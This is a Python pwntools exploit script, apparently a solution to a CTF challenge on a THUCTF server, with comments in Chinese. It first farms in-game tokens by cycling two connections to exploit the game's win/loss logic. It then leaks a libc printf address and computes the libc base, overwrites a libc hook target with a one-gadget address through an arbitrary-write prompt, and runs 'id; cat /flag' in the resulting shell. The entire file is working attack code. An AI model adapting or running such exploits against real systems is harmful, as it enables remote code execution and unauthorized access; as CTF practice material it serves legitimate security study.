#!/usr/bin/env python3
from pwn import *
import re
import time

# === 配置 ===
HOST = "chal.thuctf.redbud.info"
PORT = 33620
TARGET_TOKEN = 590558003
USER = b"fku"
PASS = b"fku"

# Libc Offsets (Ubuntu 22.04 / glibc 2.35)
OFFSET_PRINTF = 0x606f0
OFFSET_HOOK   = 0x2169f8  # rbx 指向的数组基址
OFFSET_GADGET = 0xebc81   # rcx == 0 (最佳 Gadget)

context.arch = "amd64"
context.log_level = "info"

def parse_token(io):
    try:
        data = io.recv(timeout=1)
        if b"fortune tokens" not in data: 
            data += io.recv(timeout=0.5)
        m = re.findall(br"have (\d+) fortune tokens", data)
        if m:
            return int(m[-1])
        return 0
    except: 
        return 0

def login_new():
    """创建一个新的连接并登录"""
    c = remote(HOST, PORT)
    c.recvuntil(b"nickname:")
    c.sendline(USER)
    c.recvuntil(b"passphrase:")
    c.sendline(PASS)
    c.recvuntil(b"> ")
    return c

def farm_tokens():
    log.info("⚠️ Token 不足，正在自动刷分...")
    
    # 初始化两个连接
    a = login_new()
    b = login_new()
    
    # 获取初始 Token
    a.sendline(b"2")
    a.recvuntil(b"> ")
    tok = parse_token(a)
    
    while tok < TARGET_TOKEN:
        # A 玩一把
        a.sendline(b"1")
        a.recvuntil(b"> ")
        a.sendline(b"1")
        resp = a.recvuntil(b"> ")
        
        if b"doubled" in resp or b"Jackpot" in resp:
            # 赢了：更新 Token，B 重连
            m = re.search(br"have (\d+) fortune", resp)
            if m: tok = int(m.group(1))
            try: 
                b.close()
            except: 
                pass
            b = login_new()
        else:
            # 输了：B 刷新，A 重连
            b.sendline(b"2")
            resp_b = b.recvuntil(b"> ")
            m = re.search(br"have (\d+) fortune", resp_b)
            if m: tok = int(m.group(1))
            try: 
                a.close()
            except: 
                pass
            a = login_new()
            
    try: 
        b.close()
    except: 
        pass
    log.success(f"✅ 刷分完成！Token: {tok}")
    return a

def exploit():
    # 1. 连接
    io = remote(HOST, PORT)
    io.recvuntil(b"nickname:")
    io.sendline(USER)
    io.recvuntil(b"passphrase:")
    io.sendline(PASS)
    menu = io.recvuntil(b"> ")
    
    # 解析 Token
    m = re.search(br"have (\d+) fortune", menu)
    token = int(m.group(1)) if m else 0
    log.info(f"Current Token: {token}")
    
    # 如果 Token 不足，切换到刷分模式
    if token < TARGET_TOKEN:
        io.close()
        io = farm_tokens()

    # 2. 泄露 Libc
    io.sendline(b"2")
    try:
        leak_data = io.recvuntil(b"!!!", timeout=5)
        m = re.search(br"printf @ (0x[0-9a-fA-F]+)", leak_data)
        if not m: 
            log.error("Leak 失败，可能 Token 不足")
            return
        printf_addr = int(m.group(1), 16)
    except: 
        log.error("Leak 接收超时")
        return

    libc_base = printf_addr - OFFSET_PRINTF
    real_target = libc_base + OFFSET_HOOK
    
    # === 关键修正：目标地址减 1 ===
    # 规避 scanf 留下的 \n 导致的错位写入
    target_addr = real_target - 1 
    
    gadget_addr = libc_base + OFFSET_GADGET
    
    log.success(f"Libc Base:   {hex(libc_base)}")
    log.info(f"Real Target: {hex(real_target)}")
    log.info(f"Write Addr:  {hex(target_addr)} (Offset -1 for newline fix)")
    log.info(f"Gadget:      {hex(gadget_addr)}")
    
    # 3. 发送 Payload
    io.sendline(b"3")
    io.recvuntil(b"Lucky address:")
    
    # 去掉 0x 前缀
    addr_str = hex(target_addr)[2:]
    io.sendline(addr_str.encode())
    
    io.recvuntil(b"Firecracker payload:")
    
    # 构造 Payload
    # 这里的 \n 会被写到 real_target - 1 的位置
    # 这里的 gadget_addr 会被写到 real_target 的位置 (完美对齐)
    payload = p64(gadget_addr).ljust(0x38, b'\x00')
    io.send(payload)
    
    log.success("Payload 发送完毕! 正在等待 Shell...")
    
    # 4. Get Shell
    time.sleep(1)
    
    # 尝试发送命令
    try:
        io.sendline(b"echo PWNED; id; cat /flag")
        resp = io.recv(timeout=2)
        print(resp.decode(errors='ignore'))
    except:
        pass
    
    io.interactive()

if __name__ == "__main__":
    exploit()